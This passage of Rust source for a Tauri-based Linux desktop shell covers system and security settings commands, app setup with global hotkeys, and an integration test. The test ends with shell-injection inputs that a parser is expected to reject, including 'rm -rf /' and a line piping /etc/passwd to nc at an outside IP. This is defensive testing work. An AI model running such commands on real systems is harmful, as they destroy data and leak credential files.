async fn cmd_sec_check_updates() -> Result<AptUpdateSummary, String> {
    tokio::task::spawn_blocking(check_apt_updates_linux)
        .await
        .map_err(|e| format!("Task join error: {}", e))
}

#[tauri::command]
async fn cmd_sec_run_upgrade(security_only: bool) -> Result<String, String> {
    tokio::task::spawn_blocking(move || run_apt_security_upgrade_linux(security_only))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_sec_set_unattended(enable: bool) -> Result<bool, String> {
    tokio::task::spawn_blocking(move || set_unattended_upgrades_linux(enable))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_sec_set_sshd(enable: bool) -> Result<bool, String> {
    tokio::task::spawn_blocking(move || set_sshd_enabled_linux(enable))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_sec_change_password(current_pwd: String, new_pwd: String) -> Result<String, String> {
    tokio::task::spawn_blocking(move || change_linux_password_linux(current_pwd, new_pwd))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

// --- Network Advanced, Input/IME, GTK Theme, Default Apps, Autostart, Time & About ---
#[tauri::command]
async fn cmd_sys_network_advanced() -> Result<NetworkAdvancedOverview, String> {
    tokio::task::spawn_blocking(get_network_advanced_linux)
        .await
        .map_err(|e| format!("Task join error: {}", e))
}

#[tauri::command]
async fn cmd_sys_set_airplane_mode(enabled: bool) -> Result<bool, String> {
    tokio::task::spawn_blocking(move || set_airplane_mode_linux(enabled))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_sys_toggle_nm_connection(name: String, up: bool) -> Result<String, String> {
    tokio::task::spawn_blocking(move || toggle_nm_connection_linux(name, up))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_sys_set_dns(conn_name: String, dns_raw: String) -> Result<String, String> {
    tokio::task::spawn_blocking(move || set_connection_dns_linux(conn_name, dns_raw))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_sys_get_input() -> Result<InputSettingsOverview, String> {
    tokio::task::spawn_blocking(get_input_settings_linux)
        .await
        .map_err(|e| format!("Task join error: {}", e))
}

#[tauri::command]
async fn cmd_sys_apply_input(
    tap_to_click: bool,
    natural_scrolling: bool,
    disable_while_typing: bool,
    pointer_speed: f64,
    keyboard_layout: String,
    repeat_delay_ms: u32,
    repeat_rate: u32,
) -> Result<InputSettingsOverview, String> {
    tokio::task::spawn_blocking(move || {
        apply_input_settings_linux(
            tap_to_click,
            natural_scrolling,
            disable_while_typing,
            pointer_speed,
            keyboard_layout,
            repeat_delay_ms,
            repeat_rate,
        )
    })
    .await
    .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_sys_launch_ime_config() -> Result<String, String> {
    tokio::task::spawn_blocking(launch_ime_config_linux)
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_sys_get_gtk_theme() -> Result<GtkThemeSettings, String> {
    tokio::task::spawn_blocking(get_gtk_theme_settings_linux)
        .await
        .map_err(|e| format!("Task join error: {}", e))
}

#[tauri::command]
async fn cmd_sys_save_gtk_theme(
    prefer_dark: bool,
    theme_name: String,
    icon_theme: String,
    cursor_theme: String,
) -> Result<GtkThemeSettings, String> {
    tokio::task::spawn_blocking(move || {
        save_gtk_theme_settings_linux(prefer_dark, theme_name, icon_theme, cursor_theme)
    })
    .await
    .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_sys_get_default_apps() -> Result<DefaultAppsOverview, String> {
    tokio::task::spawn_blocking(get_default_apps_linux)
        .await
        .map_err(|e| format!("Task join error: {}", e))
}

#[tauri::command]
async fn cmd_sys_set_default_app(
    role: String,
    desktop_id: String,
) -> Result<DefaultAppsOverview, String> {
    tokio::task::spawn_blocking(move || set_default_app_linux(role, desktop_id))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_sys_list_autostart() -> Result<Vec<AutostartEntry>, String> {
    tokio::task::spawn_blocking(list_autostart_entries_linux)
        .await
        .map_err(|e| format!("Task join error: {}", e))
}

#[tauri::command]
async fn cmd_sys_toggle_autostart(
    file_name: String,
    enabled: bool,
) -> Result<Vec<AutostartEntry>, String> {
    tokio::task::spawn_blocking(move || toggle_autostart_entry_linux(file_name, enabled))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_sys_remove_autostart(file_name: String) -> Result<Vec<AutostartEntry>, String> {
    tokio::task::spawn_blocking(move || remove_autostart_entry_linux(file_name))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_sys_time_about() -> Result<TimeAndSystemAbout, String> {
    tokio::task::spawn_blocking(get_time_and_about_linux)
        .await
        .map_err(|e| format!("Task join error: {}", e))
}

#[tauri::command]
async fn cmd_sys_set_ntp(enabled: bool) -> Result<bool, String> {
    tokio::task::spawn_blocking(move || set_ntp_enabled_linux(enabled))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_sys_set_timezone(tz: String) -> Result<String, String> {
    tokio::task::spawn_blocking(move || set_timezone_linux(tz))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_sys_set_hostname(host: String) -> Result<String, String> {
    tokio::task::spawn_blocking(move || set_hostname_linux(host))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[tauri::command]
async fn cmd_sys_open_fallback_tool(tool_key: String) -> Result<String, String> {
    tokio::task::spawn_blocking(move || open_fallback_tool_linux(tool_key))
        .await
        .map_err(|e| format!("Task join error: {}", e))?
}

#[cfg_attr(mobile, tauri::mobile_entry_point)]
pub fn run() {
    // Handle instant CLI hotkey/control flags (`--toggle-spotlight`, `--lock`, `--open-settings`)
    // and single-instance focus handoff cleanly before initializing WebKitGTK!
    if ipc_control::handle_cli_or_single_instance() {
        return;
    }

    let is_startup_mode = std::env::args().any(|a| a == "--startup");
    log_line(&format!("=== Aether Debian Zen Notch started (startup={}) ===", is_startup_mode));

    let perf_state = LinuxPerfState::new();
    let perf_for_setup = perf_state.clone();

    tauri::Builder::default()
        .plugin(tauri_plugin_opener::init())
        .plugin(tauri_plugin_global_shortcut::Builder::new().build())
        .manage(MonitorState::new())
        .manage(ScanCancelState::new())
        .manage(BackdropState::new())
        .manage(LockIdleState::new())
        .manage(DisplaySafetyState::new())
        .manage(perf_state)
        .setup(move |app| {
            ipc_control::start_ipc_server(app.handle().clone());
            perf_for_setup.spawn_background_loops();
            if is_startup_mode {
                let _ = apply_saved_display_layout_if_exists();
            }
            if let Some(main_win) = app.get_webview_window("main") {
                let app_handle = app.handle().clone();
                let main_clone = main_win.clone();
                main_win.on_window_event(move |event| {
                    if let tauri::WindowEvent::CloseRequested { api, .. } = event {
                        let hud_active = app_handle.get_webview_window("island").is_some()
                            || app_handle.get_webview_window("desktop_clock").is_some();
                        if hud_active {
                            api.prevent_close();
                            let _ = main_clone.hide();
                        }
                    }
                });

                if is_startup_mode {
                    let _ = main_win.hide();
                    let _ = set_desktop_bundle_linux(app.handle(), true);
                    if load_lock_config_sync().show_on_startup {
                        let h_boot = app.handle().clone();
                        tauri::async_runtime::spawn(async move {
                            tokio::time::sleep(std::time::Duration::from_millis(650)).await;
                            set_lock_curtain_visible(&h_boot, true);
                        });
                    }
                }
            }

            // Watchdog: fullscreen & manual-collapse auto-hide + top-edge peek for Zen Notch
            let h_watch = app.handle().clone();
            tauri::async_runtime::spawn(async move {
                let fs_hidden = std::sync::atomic::AtomicBool::new(false);
                let mut interval = tokio::time::interval(std::time::Duration::from_millis(320));
                loop {
                    interval.tick().await;
                    if h_watch.get_webview_window("island").is_some() {
                        sync_island_fullscreen_state(&h_watch, &fs_hidden);
                    }
                }
            });

            // Idle Lock Curtain watcher
            let h_idle = app.handle().clone();
            let idle_cfg = app.state::<LockIdleState>().0.clone();
            tauri::async_runtime::spawn(async move {
                let mut interval = tokio::time::interval(std::time::Duration::from_secs(5));
                loop {
                    interval.tick().await;
                    let mins = idle_cfg.load(Ordering::SeqCst);
                    if mins > 0 && !is_lock_curtain_visible(&h_idle) {
                        if get_system_idle_seconds_linux() >= (mins as u64) * 60 {
                            set_lock_curtain_visible(&h_idle, true);
                        }
                    }
                }
            });

            // Global Hotkeys (ignore registration failure gracefully in headless/nested sessions)
            let h1 = app.handle().clone();
            let _ = app.global_shortcut().on_shortcut(
                Shortcut::new(Some(Modifiers::ALT), Code::Space),
                move |_a, _s, ev| {
                    if ev.state() == ShortcutState::Pressed {
                        let h = h1.clone();
                        let _ = h1.run_on_main_thread(move || {
                            let _ = toggle_spotlight_from_hotkey(&h);
                        });
                    }
                },
            );

            let h2 = app.handle().clone();
            let _ = app.global_shortcut().on_shortcut(
                Shortcut::new(Some(Modifiers::CONTROL | Modifiers::SHIFT), Code::Space),
                move |_a, _s, ev| {
                    if ev.state() == ShortcutState::Pressed {
                        let h = h2.clone();
                        let _ = h2.run_on_main_thread(move || {
                            let _ = toggle_spotlight_from_hotkey(&h);
                        });
                    }
                },
            );

            let h_lock = app.handle().clone();
            let _ = app.global_shortcut().on_shortcut(
                Shortcut::new(Some(Modifiers::ALT), Code::KeyL),
                move |_a, _s, ev| {
                    if ev.state() == ShortcutState::Pressed {
                        let h = h_lock.clone();
                        let _ = h_lock.run_on_main_thread(move || {
                            if !is_lock_curtain_visible(&h) {
                                set_lock_curtain_visible(&h, true);
                            }
                        });
                    }
                },
            );

            let h_super_l = app.handle().clone();
            let _ = app.global_shortcut().on_shortcut(
                Shortcut::new(Some(Modifiers::SUPER), Code::KeyL),
                move |_a, _s, ev| {
                    if ev.state() == ShortcutState::Pressed {
                        let h = h_super_l.clone();
                        let _ = h_super_l.run_on_main_thread(move || {
                            if !is_lock_curtain_visible(&h) {
                                set_lock_curtain_visible(&h, true);
                            }
                        });
                    }
                },
            );

            let h_exp = app.handle().clone();
            let _ = app.global_shortcut().on_shortcut(
                Shortcut::new(Some(Modifiers::CONTROL | Modifiers::SHIFT), Code::KeyE),
                move |_a, _s, ev| {
                    if ev.state() == ShortcutState::Pressed {
                        let h = h_exp.clone();
                        tauri::async_runtime::spawn(async move {
                            if !is_lock_curtain_visible(&h) {
                                let _ = focus_main_and_switch(&h, "explorer".into());
                            }
                        });
                    }
                },
            );

            let h_tm = app.handle().clone();
            let _ = app.global_shortcut().on_shortcut(
                Shortcut::new(Some(Modifiers::CONTROL | Modifiers::SHIFT), Code::KeyM),
                move |_a, _s, ev| {
                    if ev.state() == ShortcutState::Pressed {
                        let h = h_tm.clone();
                        tauri::async_runtime::spawn(async move {
                            if !is_lock_curtain_visible(&h) {
                                let _ = focus_main_and_switch(&h, "taskmgr".into());
                            }
                        });
                    }
                },
            );

            let h_disk = app.handle().clone();
            let _ = app.global_shortcut().on_shortcut(
                Shortcut::new(Some(Modifiers::CONTROL | Modifiers::SHIFT), Code::KeyD),
                move |_a, _s, ev| {
                    if ev.state() == ShortcutState::Pressed {
                        let h = h_disk.clone();
                        tauri::async_runtime::spawn(async move {
                            if !is_lock_curtain_visible(&h) {
                                let _ = focus_main_and_switch(&h, "disk".into());
                            }
                        });
                    }
                },
            );

            let h_perf = app.handle().clone();
            let _ = app.global_shortcut().on_shortcut(
                Shortcut::new(Some(Modifiers::CONTROL | Modifiers::SHIFT), Code::KeyP),
                move |_a, _s, ev| {
                    if ev.state() == ShortcutState::Pressed {
                        let h = h_perf.clone();
                        tauri::async_runtime::spawn(async move {
                            if !is_lock_curtain_visible(&h) {
                                let _ = toggle_perf_bento(&h);
                            }
                        });
                    }
                },
            );

            let h_set = app.handle().clone();
            let _ = app.global_shortcut().on_shortcut(
                Shortcut::new(Some(Modifiers::CONTROL | Modifiers::SHIFT), Code::KeyI),
                move |_a, _s, ev| {
                    if ev.state() == ShortcutState::Pressed {
                        let h = h_set.clone();
                        tauri::async_runtime::spawn(async move {
                            if !is_lock_curtain_visible(&h) {
                                let _ = focus_main_and_switch(&h, "settings".into());
                            }
                        });
                    }
                },
            );

            // Global Scenarios hotkeys: Ctrl+Alt+1..5
            let scenario_keys = [
                (Code::Digit1, "gaming"),
                (Code::Digit2, "coding"),
                (Code::Digit3, "research"),
                (Code::Digit4, "relax"),
                (Code::Digit5, "cinema"),
            ];
            for (code, sc_id) in scenario_keys {
                let perf_hk = perf_for_setup.clone();
                let sc_name = sc_id.to_string();
                let _ = app.global_shortcut().on_shortcut(
                    Shortcut::new(Some(Modifiers::CONTROL | Modifiers::ALT), code),
                    move |_a, _s, ev| {
                        if ev.state() == ShortcutState::Pressed {
                            let st = perf_hk.clone();
                            let id = sc_name.clone();
                            tauri::async_runtime::spawn_blocking(move || {
                                let _ = st.apply_scenario(&id);
                            });
                        }
                    },
                );
            }

            Ok(())
        })
        .invoke_handler(tauri::generate_handler![
            cmd_get_drives,
            cmd_get_quick_access,
            cmd_list_directory,
            cmd_preview_file,
            cmd_fuzzy_search,
            cmd_folder_size,
            cmd_create_folder,
            cmd_rename_item,
            cmd_delete_to_trash,
            cmd_open_item,
            cmd_reveal_in_explorer,
            cmd_system_snapshot,
            cmd_mini_telemetry,
            cmd_kill_process,
            cmd_set_priority,
            cmd_scan_disk,
            cmd_cancel_disk_scan,
            cmd_find_duplicates,
            cmd_scan_temp_clean,
            cmd_reveal_hud,
            cmd_toggle_notch_drawer,
            cmd_hide_notch_drawer,
            cmd_get_workspaces,
            cmd_switch_workspace,
            cmd_toggle_perf_bento,
            cmd_hide_perf_bento,
            cmd_perf_get_config,
            cmd_perf_get_telemetry,
            cmd_perf_apply_scenario,
            cmd_perf_set_power_profile,
            cmd_perf_set_power_tuning,
            cmd_perf_set_thermal_policy,
            cmd_perf_set_refresh_rate,
            cmd_perf_apply_color_grade,
            cmd_perf_reset_color_grade,
            cmd_perf_apply_keyboard,
            cmd_perf_open_scenario_tabs,
            cmd_perf_save_automation,
            cmd_perf_upsert_scenario,
            cmd_perf_delete_scenario,
            cmd_audio_studio_snapshot,
            cmd_audio_set_balance,
            cmd_audio_set_mic,
            cmd_audio_set_app_session,
            cmd_audio_apply_eq,
            cmd_audio_open_mixer,
            cmd_audio_open_eq,
            cmd_toggle_wifi_flyout,
            cmd_hide_wifi_flyout,
            cmd_toggle_audio_flyout,
            cmd_hide_audio_flyout,
            cmd_toggle_calendar_flyout,
            cmd_hide_calendar_flyout,
            cmd_open_quick_flyout,
            cmd_hide_quick_flyout,
            cmd_get_wifi_overview,
            cmd_connect_wifi,
            cmd_disconnect_wifi,
            cmd_get_audio_overview,
            cmd_set_master_volume,
            cmd_set_master_mute,
            cmd_set_default_audio_device,
            cmd_set_brightness,
            cmd_open_lock_curtain,
            cmd_unlock_curtain,
            cmd_get_lock_state,
            cmd_save_lock_settings,
            cmd_set_lock_pin,
            cmd_set_lock_auth_mode,
            cmd_sync_lock_wallpaper,
            cmd_hide_spotlight,
            cmd_get_island_config,
            cmd_save_island_config,
            cmd_list_pinned_apps,
            cmd_list_background_apps,
            cmd_quit_background_app,
            cmd_open_native_tray,
            cmd_toggle_tray_overflow,
            cmd_hide_tray_overflow,
            cmd_collapse_island,
            cmd_quick_file_search,
            cmd_set_backdrop,
            cmd_toggle_hud,
            cmd_set_desktop_bundle,
            cmd_apply_silk_wallpaper,
            cmd_set_autostart,
            cmd_get_hud_status,
            cmd_focus_main_module,
            cmd_list_installed_apps,
            cmd_list_open_windows,
            cmd_activate_window,
            cmd_system_power,
            cmd_launch_target,
            cmd_quit_app,
            cmd_displays_overview,
            cmd_displays_apply,
            cmd_displays_confirm,
            cmd_displays_revert,
            cmd_displays_set_night_light,
            cmd_displays_set_brightness,
            cmd_bt_overview,
            cmd_bt_set_power,
            cmd_bt_set_discoverable,
            cmd_bt_scan,
            cmd_bt_device_action,
            cmd_printers_overview,
            cmd_printers_discover,
            cmd_printers_add,
            cmd_printers_remove,
            cmd_printers_set_default,
            cmd_printers_test_page,
            cmd_printers_cancel_job,
            cmd_sec_overview,
            cmd_sec_ufw_status,
            cmd_sec_ufw_sync_privileged,
            cmd_sec_ufw_set_enabled,
            cmd_sec_ufw_set_defaults,
            cmd_sec_ufw_add_rule,
            cmd_sec_ufw_delete_rule,
            cmd_sec_check_updates,
            cmd_sec_run_upgrade,
            cmd_sec_set_unattended,
            cmd_sec_set_sshd,
            cmd_sec_change_password,
            cmd_sys_network_advanced,
            cmd_sys_set_airplane_mode,
            cmd_sys_toggle_nm_connection,
            cmd_sys_set_dns,
            cmd_sys_get_input,
            cmd_sys_apply_input,
            cmd_sys_launch_ime_config,
            cmd_sys_get_gtk_theme,
            cmd_sys_save_gtk_theme,
            cmd_sys_get_default_apps,
            cmd_sys_set_default_app,
            cmd_sys_list_autostart,
            cmd_sys_toggle_autostart,
            cmd_sys_remove_autostart,
            cmd_sys_time_about,
            cmd_sys_set_ntp,
            cmd_sys_set_timezone,
            cmd_sys_set_hostname,
            cmd_sys_open_fallback_tool,
        ])
        .build(tauri::generate_context!())
        .expect("error while building Aether Debian")
        .run(|_app_handle, event| {
            if matches!(event, tauri::RunEvent::Exit) {
                ipc_control::cleanup_ipc_socket();
                reset_xrandr_gamma_linux();
            }
        });
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::collections::HashMap;

    #[test]
    fn test_debian_core_engines() {
        let drives = get_drives();
        assert!(!drives.is_empty(), "Should detect root Linux filesystem");
        let qa = get_quick_access();
        assert!(!qa.is_empty(), "Should detect Linux Quick Access paths");
        let listing = list_directory_sync("/".into(), false).expect("Should list /");
        assert!(!listing.entries.is_empty(), "/ should contain directories");

        // File CRUD + Preview + Duplicate check in /tmp
        let tmp_dir = format!("/tmp/aether_deb_test_{}", std::process::id());
        let _ = std::fs::create_dir_all(&tmp_dir);
        let sub = create_folder_sync(tmp_dir.clone(), "sub_test".into()).expect("create_folder");
        assert!(std::path::Path::new(&sub).exists());
        let renamed = rename_item_sync(sub, "sub_renamed".into()).expect("rename");
        assert!(std::path::Path::new(&renamed).exists());
        let f1 = format!("{}/a.txt", tmp_dir);
        let f2 = format!("{}/b.txt", tmp_dir);
        let payload = "Aether Debian Zen Notch Test Payload\n".repeat(40);
        std::fs::write(&f1, &payload).unwrap();
        std::fs::write(&f2, &payload).unwrap();
        let prev = preview_file_sync(f1.clone()).expect("preview_file");
        assert_eq!(prev.kind, "text");
        let dups = find_duplicates_sync(tmp_dir.clone(), 1024).expect("find_duplicates");
        assert_eq!(dups.groups.len(), 1, "Should detect exact BLAKE3 duplicate pair");
        let _ = delete_to_trash_sync(vec![tmp_dir]);

        // System Monitor & Linux Ports
        let monitor = MonitorState::new();
        let snap = get_snapshot(&monitor).expect("system snapshot");
        assert!(snap.process_count >= 1);
        let _ports = sys_monitor::collect_linux_ports(&HashMap::new());

        // Taskbar v2, Pinned Apps, Background Apps, Workspaces
        let cfg = load_island_config_sync();
        assert!(cfg.show_pinned_apps);
        let _pinned = list_pinned_taskbar_apps_sync(false);
        let _bg = list_background_apps_sync();
        let ws = get_workspaces_linux();
        assert!(ws.total >= 1);

        // Lock Screen (must reject empty & wrong secrets, accept valid custom password)
        let lock_st = get_lock_public_state_sync();
        assert!(!lock_st.display_name.is_empty());
        assert!(!verify_lock_credential_sync("").unwrap(), "Empty secret must never unlock");
        let _ = set_lock_pin_sync("AetherTest!2026".into()).expect("set custom password");
        assert!(verify_lock_credential_sync("AetherTest!2026").unwrap());
        assert!(!verify_lock_credential_sync("WrongPass").unwrap());
        let _ = set_lock_auth_mode_sync("system".into()).expect("restore system PAM mode");

        // Universal Performance & Kelvin Math + Audio Studio + Wi-Fi
        let perf = LinuxPerfState::new();
        let tel = perf.get_telemetry();
        assert!(!tel.supported_hz.is_empty());
        let (r, g, b) = linux_perf::kelvin_to_rgb(6500);
        assert!(r > 0.9 && g > 0.9 && b > 0.9);
        let _audio = get_audio_overview_linux(false).expect("audio overview");
        let _studio = get_audio_studio_snapshot_linux().expect("audio studio");
        let _wifi = get_wifi_overview_sync(false);
        let _clean = scan_safe_temp_clean_sync();

        // Standalone System Settings & Security Hardening checks
        let disp_state = DisplaySafetyState::new();
        let _disp = get_display_overview_linux(&disp_state).expect("display overview");
        let _bt = get_bluetooth_overview_linux().expect("bluetooth overview");
        let _printers = get_printers_overview_linux().expect("printers overview");
        let sec = get_security_overview_linux();
        assert!(sec.score <= 100);
        assert!(matches!(
            sec.ufw.default_incoming.as_str(),
            "deny" | "reject" | "allow"
        ));
        let about = get_time_and_about_linux();
        assert!(!about.os_name.is_empty());
        assert!(!about.common_timezones.is_empty());
        let _gtk = get_gtk_theme_settings_linux();
        let _defs = get_default_apps_linux();
        let _auto = list_autostart_entries_linux();

        // Shell-injection hardening check on launch_target parser
        assert_eq!(
            shell_hud::parse_safe_exec_argv("firefox-esr --new-tab %u").unwrap(),
            vec!["firefox-esr", "--new-tab"]
        );
        assert!(shell_hud::parse_safe_exec_argv("firefox; rm -rf /").is_err());
        assert!(shell_hud::parse_safe_exec_argv("echo $(whoami)").is_err());
        assert!(shell_hud::parse_safe_exec_argv("cat /etc/passwd | nc 1.2.3.4 99").is_err());
    }
}
